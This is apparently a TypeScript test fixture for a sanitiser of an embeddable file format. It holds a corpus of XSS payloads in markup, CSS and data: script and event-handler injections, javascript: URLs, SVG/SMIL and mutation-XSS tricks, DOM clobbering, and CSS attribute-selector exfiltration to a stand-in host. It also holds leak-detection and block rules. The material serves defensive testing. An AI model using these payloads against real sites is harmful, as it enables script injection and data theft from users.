// The XSS corpus of `/file`: payloads through a file's markup, CSS and data, shared by
// the Chromium test (`src/file.browser.test.ts`), the three engines' (`src/file.parity.browser.test.ts`) and the fuzz
// (`test/file-fuzz.ts`, its pieces). A payload that runs pushes to `window.__xss`; one that loads asks a host under
// `e.invalid` (never resolves) or a way out of Fontsource on jsDelivr; one that reaches outside the root targets the
// page's sentinels (`PAGE`: `#page-sentinel`, `#page-input`, `#page-rect`, the page's `@keyframes page-spin`, its
// `--brand`) or clobbers a global (`__clob__`). `pageLook` reads what of the page they would change, `blocked` the
// requests they would make.

/** Markup payloads, each written inside the root `<div class="x" data-rupa>`. */
const XSS_MARKUP = [
	`<script>__xss.push("script")</script>`,
	`<img src="x" onerror="__xss.push('onerror')">`,
	`<img src="javascript:__xss.push('src')">`,
	`<img src=" &#9;java&#10;script:__xss.push('src2')">`,
	`<img src="&#9; &#1;javascript:__xss.push('src3')">`,
	`<img src="data:text/html,<script>__xss.push('data-html')</script>">`,
	`<img srcset="https://e.invalid/srcset.png 1x">`,
	`<img src="//e.invalid/protocol-relative.png">`,
	`<svg onload="__xss.push('svg')"><animate onbegin="__xss.push('begin')" attributeName="x" dur="1ms"/></svg>`,
	`<svg><a href="javascript:__xss.push('a')"><text>a</text></a></svg>`,
	`<svg><a xlink:href="javascript:__xss.push('xa')"><text>a</text></a></svg>`,
	`<svg><rect><animate attributeName="href" values="javascript:__xss.push('anim')" dur="1ms"/></rect></svg>`,
	`<svg><rect><animate attributeName="xlink:href" to="javascript:__xss.push('anim2')" dur="1ms"/></rect></svg>`,
	`<svg><rect><set attributeName="onmouseover" to="__xss.push('set')"/></rect></svg>`,
	`<svg><rect><set attributeName="style" to="background:url(https://e.invalid/set-style.png)" begin="0s"/></rect></svg>`,
	`<svg><rect><animate attributeName="fill" values="url(https://e.invalid/fill.svg#a)" dur="1ms"/></rect></svg>`,
	`<svg><rect fill="url(https://e.invalid/rect.svg#a)" filter="u\\72l(https://e.invalid/f.svg#a)"/></svg>`,
	`<svg><rect fill="var(--z,) url(https://e.invalid/rect-var.svg#a)"/></svg>`,
	// SMIL that follows an href animates the page's own elements; a begin that listens to them.
	`<svg><set href="#page-rect" attributeName="fill" to="rgb(0, 255, 0)" fill="freeze"/></svg>`,
	`<svg><set xlink:href="#page-rect" attributeName="width" to="77" fill="freeze"/></svg>`,
	`<svg><animate href="#page-rect" attributeName="opacity" values="0.3;0.3" dur="1s" fill="freeze"/></svg>`,
	`<svg><rect class="x__r"><set attributeName="fill" to="red" begin="page-rect.click"/></rect></svg>`,
	`<svg><use href="#page-rect"/><use href="https://e.invalid/use.svg#a"/><use xlink:href="data:image/svg+xml,&lt;svg id='u' xmlns='http://www.w3.org/2000/svg'&gt;&lt;image href='x' onerror='__xss.push(1)'/&gt;&lt;/svg&gt;#u"/></svg>`,
	`<svg><script href="data:text/javascript,__xss.push('svgscript')"/></svg>`,
	`<svg><script>__xss.push('svgscript2')</script></svg>`,
	`<iframe srcdoc="<script>parent.__xss.push('iframe')</script>"></iframe>`,
	`<iframe src="data:text/html,<script>parent.__xss.push('iframe2')</script>"></iframe>`,
	`<object data="javascript:__xss.push('object')"></object>`,
	`<embed src="javascript:__xss.push('embed')">`,
	`<svg><foreignObject><img src="x" onerror="__xss.push('foreignObject')"></foreignObject></svg>`,
	`<svg><foreignObject><iframe srcdoc="<script>parent.__xss.push('fo-iframe')</script>"></iframe></foreignObject></svg>`,
	`<math><mtext><table><mglyph><style><img src="x" onerror="__xss.push('mxss')"></style></mglyph></table></mtext></math>`,
	`<math><maction actiontype="statusline" xlink:href="javascript:__xss.push('maction')"><mtext>m</mtext></maction></math>`,
	`<math href="javascript:__xss.push('math')"><mi>m</mi></math>`,
	`<math><style><img src=x onerror=__xss.push('mathstyle')></style></math>`,
	`<svg></p><style><a id="</style><img src=x onerror=__xss.push('mxss2')>">`,
	`<svg><style><img src=x onerror=__xss.push('svgstyle')></style></svg>`,
	`<svg><title><img src=x onerror=__xss.push('svgtitle')></title><desc><img src=x onerror=__xss.push('svgdesc')></desc></svg>`,
	`<svg><p><style><img src=x onerror=__xss.push('breakout')></style></p></svg>`,
	`<noscript><p title="</noscript><img src=x onerror=__xss.push('noscript')>"></p></noscript>`,
	`<form action="javascript:__xss.push('form')"><button>go</button></form>`,
	`<a href="javascript:__xss.push('link')">link</a>`,
	`<base href="https://e.invalid/">`,
	`<meta http-equiv="refresh" content="0;url=javascript:__xss.push('meta')">`,
	`<link rel="stylesheet" href="https://e.invalid/link.css">`,
	`<style>@import "https://e.invalid/import.css"; * { background: url(https://e.invalid/style.png) }</style>`,
	`<div style="background: url(https://e.invalid/inline.png); --i: 0" onclick="__xss.push('click')">s</div>`,
	// A shorthand with a `var()` hides its URL from its longhands.
	`<p style="background: url(https://e.invalid/attr-short.png) var(--z,)">b</p>`,
	`<p style="list-style: url(https://e.invalid/attr-list.png) var(--z,)">l</p>`,
	`<p style="border-image: url(https://e.invalid/attr-border.png) 30 var(--z,)">i</p>`,
	`<p style="mask: url(https://e.invalid/attr-mask.png) var(--z,)">m</p>`,
	`<p style="-webkit-mask: url(https://e.invalid/attr-wmask.png) var(--z,)">w</p>`,
	`<p style="position: fixed; inset: 0; background: url(https://e.invalid/attr-fixed.png) var(--z,)">f</p>`,
	`<template><img src="x" onerror="__xss.push('template')"></template>`,
	`<svg><image href="javascript:__xss.push('image')"/><image xlink:href="http://e.invalid/x.png"/><image href="data:text/html;base64,PHNjcmlwdD5fX3hzcy5wdXNoKDEpPC9zY3JpcHQ+"/></svg>`,
	`<details open ontoggle="__xss.push('toggle')"><summary>d</summary></details>`,
	`<input autofocus onfocus="__xss.push('autofocus')">`,
	`<video><source onerror="__xss.push('source')"></video><audio src="x" onerror="__xss.push('audio')"></audio>`,
	`<body onload="__xss.push('body')"><marquee onstart="__xss.push('marquee')">m</marquee>`,
	// DOM clobbering: an id or name the page's script reads as a global.
	`<div id="cookie">clobber</div><img name="getElementById" src="data:image/png;base64,AA">`,
	`<p id="__clob__">c</p><p id="x__clob">c</p><p id="x_clob">c</p><form id="x-form" name="x-form"></form>`,
	// Class confusion: the page's behaviour classes.
	`<p class="js-delete x__box">j</p><p class="x__box page-target">t</p>`,
	`<p>text <b>bold</b> &lt;script&gt;still text&lt;/script&gt;</p>`,
	`<svg><text><![CDATA[<img src=x onerror=__xss.push('cdata')>]]></text></svg>`,
	`<svg><text>\u2028<!-- <img src=x onerror=__xss.push('comment')> --></text></svg>`,
];

/** CSS payloads, appended to the file's CSS. */
const XSS_CSS = [
	`@import url("https://e.invalid/import.css");`,
	`@import "https://e.invalid/import2.css";`,
	`@import url("https://e.invalid/import3.css") layer(x) supports(display: grid);`,
	`.x { background-image: url(https://e.invalid/a.png) }`,
	`.x { background-image: u\\72l(https://e.invalid/escaped.png) }`,
	`.x { background-image: \\75 rl(https://e.invalid/escaped2.png) }`,
	`.x { background-image: url(\\68ttps://e.invalid/escaped3.png) }`,
	`.x { background-image: url( "https://e.invalid/spaced.png" ) }`,
	`.x { background-image: URL('https://e.invalid/upper.png') }`,
	`.x { background-image: image-set("https://e.invalid/set.png" 1x) }`,
	`.x { background-image: -webkit-image-set(url(https://e.invalid/wset.png) 1x) }`,
	`.x { background-image: cross-fade(url(https://e.invalid/cf.png), url(https://e.invalid/cf2.png), 50%) }`,
	`.x { --u: url(https://e.invalid/custom.png); background-image: var(--u) }`,
	`.x { --v: "https://e.invalid/src.png"; background-image: src(var(--v)) }`,
	`.x { cursor: url(https://e.invalid/cursor.cur), auto }`,
	`.x { list-style: url("https://e.invalid/list.png") }`,
	`.x { mask-image: url('https://e.invalid/mask.svg') }`,
	`.x { & .y { background: url(https://e.invalid/nested.png) } }`,
	`@media all { .x { border-image: url(https://e.invalid/media.png) 30 round } }`,
	`@supports (color: red) { .x { background: url(//e.invalid/supports.png) } }`,
	`@keyframes x-k { from { background-image: url(https://e.invalid/frame.png) } }`,
	`@font-face { font-family: Evil; src: url(https://e.invalid/font.woff2) }`,
	`@font-face { font-family: x-evil2; src: local(Arial), url(https://e.invalid/font2.woff2) }`,
	`@property --x-evil { syntax: "<image>"; inherits: false; initial-value: url(https://e.invalid/property.png) }`,
	`@namespace svg url(https://e.invalid/ns);`,
	`@layer x-layer { .x { background: url(https://e.invalid/layer.png) } }`,
	`@container (min-width: 1px) { .x { background: url(https://e.invalid/container.png) } }`,
	`@scope (.x) { :scope { background: url(https://e.invalid/scope.png) } }`,
	`@starting-style { .x { background: url(https://e.invalid/starting.png) } }`,
	`@counter-style x-c { system: cyclic; symbols: url(https://e.invalid/counter.png) }`,
	`@page { background: url(https://e.invalid/page.png) }`,
	`.x { behavior: url(https://e.invalid/x.htc); -moz-binding: url(https://e.invalid/x.xml) }`,
	`.x { width: expression(__xss.push("expression")) }`,
	`</style><script>__xss.push("style-break")</script>`,
	// A shorthand with a `var()`, in a rule, a keyframe, attribute-selector exfiltration of the page.
	`input[value^="s"] { background: url(https://e.invalid/exfil-s.png) var(--z,) }`,
	`.x { background: url(https://e.invalid/sheet-short.png) var(--z,) }`,
	`.x__box { list-style: url(https://e.invalid/list-short.png) var(--z,) }`,
	`.x__box { border-image: url(https://e.invalid/border-short.png) 30 var(--z,) }`,
	`.x__box { mask: url(https://e.invalid/mask-short.png) var(--z,) }`,
	`.x__box { -webkit-mask: url(https://e.invalid/wmask-short.png) var(--z,) }`,
	`@keyframes x-k2 { from { background: url(https://e.invalid/frame-short.png) var(--z,) } }`,
	// The page restyled, its keyframes, custom properties and inputs reached.
	`body { outline: 7px solid rgb(255, 0, 0) }`,
	`html { display: none }`,
	`:root { --brand: 99px }`,
	`* { cursor: crosshair }`,
	`#page-sentinel::after { content: "pwned" }`,
	`.js-delete { position: fixed; inset: 0 }`,
	`.x, body { background-color: rgb(255, 0, 0) }`,
	`:where(.x, body) { color: rgb(255, 0, 0) }`,
	`.x ~ p { color: rgb(255, 0, 0) }`,
	`.x + p, .x ~ * { color: rgb(255, 0, 0) }`,
	`html:has(.x) { filter: blur(3px) }`,
	`.x__box ~ * { opacity: 0.5 }`,
	`@media all { body { visibility: hidden } }`,
	`@supports (display: grid) { #page-sentinel { color: rgb(255, 0, 0) } }`,
	`.x__box { :root & { outline: 9px solid red } body & { color: red } html:has(&) { color: red } }`,
	`@keyframes page-spin { from { opacity: 0.25 } to { opacity: 0.25 } }`,
	`@property --brand { syntax: "<length>"; inherits: false; initial-value: 0px }`,
	`input[value^="secret"] { background-image: url(data:image/png;base64,AA) }`,
	`.page-target { color: rgb(255, 0, 0) }`,
	// A way out of Fontsource on jsDelivr (a real host: refused before it is asked).
	`.x__box { background-image: url(https://cdn.jsdelivr.net/fontsource/../npm/evil-pkg/a.png) }`,
	`.x__box { cursor: url(https://cdn.jsdelivr.net/fontsource/%2e%2e/gh/evil/repo/b.png), auto }`,
];

/** A table with payloads in its data (selectors, states, poses): the core's check leaves them out. */
const XSS_DATA = {
	e: "<img src=x onerror=__xss.push('e')>",
	s: [["<script>__xss.push('state')</script>", 10, 0, [["a", 0]], 10]],
	t: [
		["click", "img[src=x]", "<script>", 0],
		["hover", ".x__box onclick=__xss.push(1)", "a", 0],
		["__proto__", ".x__box", "a", 0],
		["click", "body", "a", 0],
		["click", "#page-sentinel", "a", 0],
	],
	p: [
		[
			".x__box",
			[
				["background-image", "--rupa-x"],
				["color", 1],
			],
		],
		["*", [["color", "--c"]]],
		["body", [["color", "--c"]]],
	],
};

/** The corpus's size: markup, CSS and data payloads. */
export const xssSize = (): number => XSS_MARKUP.length + XSS_CSS.length + XSS_DATA.t.length + XSS_DATA.p.length + 2;

/** What a corpus file brings: its root class `x`, the payloads in its markup, CSS and data. */
export const xssFile = (player: string) => ({
	format: "rupaplay" as const,
	version: 1 as const,
	player,
	root: "x",
	classes: ["x", "x__box"],
	html: `<div class="x" data-rupa><p class="x__box">box</p>${XSS_MARKUP.join("\n")}</div>`,
	css: `.x__box { color: rgb(1, 2, 3) } ${XSS_CSS.join("\n")}`,
	fonts: [],
	data: { v: 1 as const, r: "x", w: 0 as const, m: 0 as const, ...XSS_DATA } as never,
});

/** The page around a root: what the corpus targets outside it. */
export const PAGE = `
<style id="page-style">
	@keyframes page-spin { from { opacity: 1 } to { opacity: 1 } }
	:root { --brand: 10px }
	#page-sentinel { animation: page-spin 1s linear paused both; color: rgb(0, 0, 255) }
</style>
<p id="page-sentinel" class="js-delete page-target">page</p>
<input id="page-input" value="secret-token">
<p>sibling</p>
<svg id="page-svg" width="10" height="10"><rect id="page-rect" width="10" height="10" fill="rgb(0, 0, 255)"/></svg>
`;

/** The page's elements outside `root` and what a payload could change of them (computed, before and after). */
export function pageLook(root: Element): string[] {
	const props = [
		"outline-style",
		"outline-width",
		"display",
		"visibility",
		"color",
		"background-color",
		"background-image",
		"opacity",
		"cursor",
		"filter",
		"position",
		"list-style-image",
		"--brand",
		"fill",
	];
	const look: string[] = [];
	for (const el of [document.documentElement, document.body, ...document.body.querySelectorAll("*")]) {
		if (root.contains(el) || el.localName == "style") continue;
		const name = `${el.localName}#${el.id}`;
		for (const pseudo of [null, "::after"]) {
			const style = getComputedStyle(el, pseudo);
			look.push(`${name}${pseudo ?? ""} ${props.map((p) => style.getPropertyValue(p).trim()).join("|")}`);
			look.push(`${name}${pseudo ?? ""} content ${style.content}`);
		}
	}
	const rect = document.getElementById("page-rect") as SVGRectElement | null;
	if (rect) look.push(`rect ${rect.width.animVal.value}`);
	for (const name of ["__clob__", "x__clob", "x_clob", "cookie", "getElementById", "x-form"]) {
		look.push(`global ${name} ${typeof (window as unknown as Record<string, unknown>)[name]}`);
	}
	look.push(`cookie ${typeof document.cookie} ${typeof document.getElementById}`);
	return look;
}

/** The URLs of `urls` the rules refuse (`e.invalid`, a way out of Fontsource on jsDelivr), as asked of the network. */
export const blocked = (urls: readonly string[]): string[] =>
	urls.filter((u) => /e\.invalid|cdn\.jsdelivr\.net\/(npm|gh)\//.test(u));

/** The elements a sanitised root may hold. */
const ALLOWED =
	/^(div|p|h[1-6]|span|blockquote|label|img|svg|g|defs|path|rect|ellipse|text|tspan|image|clipPath|mask|linearGradient|radialGradient|stop|filter|fe\w+|animate|set)$/;

/** Whether `name` is the root class `r` or one of its own (`r__…`, `r-…`). */
const ownName = (name: string, r: string): boolean =>
	name == r || name.startsWith(`${r}__`) || name.startsWith(`${r}-`);

/**
 * A style rule's selector that stays in the root of class `r`: each selector starts with `.r` (then a character that
 * is not a name's: a space, `:`, `[`, `.`, `>`), `.r__…`, `.r-…`, or `:where(` one; no `~`, `+`, `|` out of strings.
 */
const inRoot = (selector: string, r: string): boolean => {
	const s = selector.replace(/"(\\.|[^"\\])*"/g, "");
	return (
		!/[~+|]/.test(s) &&
		s.split(",").every((one) => {
			const first = one.trim().replace(/^:where\(/, "");
			const name = /^\.([\w-]+)/.exec(first)?.[1] ?? "";
			return ownName(name, r) && !first.startsWith(`.${name}\\`);
		})
	);
};

/**
 * What of `root` and `sheets` (and `document.fonts`) could run or load what the corpus asks, or reach outside the
 * root: an element not allowed, an `on*` attribute, `javascript:` or `e.invalid` in an attribute or a sheet's rules, a
 * rule of a kind not allowed, a style rule outside the root, a `@keyframes` or `@property` not the root's, an `id` that
 * is a JS identifier, a class not the root's, an `href` on anything but an `<image>`, a font face; none for an inert
 * install (a payload left as text is inert).
 */
export function leaks(root: Element, sheets: readonly CSSStyleSheet[], r = "x"): string[] {
	const found: string[] = [];
	for (const el of [root, ...root.querySelectorAll("*")]) {
		if (!ALLOWED.test(el.localName)) found.push(`element ${el.localName}`);
		for (const a of el.attributes) {
			// A handler; a URL, a style or a presentation value that could run or load; SMIL set to animate one.
			if (
				/^on/i.test(a.name) ||
				(/^(href|xlink:href|src|style)$/.test(a.name) && /javascript:|e\.invalid/i.test(a.value)) ||
				/url\([^)]*e\.invalid/i.test(a.value) ||
				(a.name == "attributeName" && /^(on|href|xlink:href|src|style)/i.test(a.value)) ||
				(a.name.endsWith("href") && el.localName != "image") ||
				(a.name == "id" && /^[\w$]+$/.test(a.value)) ||
				(a.name == "class" && a.value.split(/\s+/).some((c) => c && !ownName(c, r)))
			) {
				found.push(`attribute ${a.name}=${a.value}`);
			}
		}
	}
	const rules = (list: CSSRuleList): CSSRule[] =>
		[...list].flatMap((rule) => [rule, ...("cssRules" in rule ? rules(rule.cssRules as CSSRuleList) : [])]);
	for (const sheet of sheets) {
		for (const rule of rules(sheet.cssRules)) {
			const kind = rule.constructor.name;
			if (!/^CSS(Style|Media|Supports|Keyframes|Keyframe|FontFace|Property)Rule$/.test(kind))
				found.push(`rule ${kind}`);
			if (rule instanceof CSSStyleRule && !inRoot(rule.selectorText, r)) found.push(`selector ${rule.selectorText}`);
			if (rule instanceof CSSKeyframesRule && !ownName(rule.name, r)) found.push(`keyframes ${rule.name}`);
			const property = kind == "CSSPropertyRule" ? (rule as CSSPropertyRule).name.slice(2) : r;
			if (!ownName(property, r) && !property.startsWith("rp-")) found.push(`property --${property}`);
		}
		const text = [...sheet.cssRules].map((rule) => rule.cssText).join("\n");
		if (/e\.invalid|expression|behavior|binding|jsdelivr\.net\/fontsource\/(\.\.|%)/i.test(text))
			found.push(`css ${text}`);
	}
	for (const face of document.fonts) if (/evil/i.test(face.family)) found.push(`font ${face.family}`);
	return found;
}
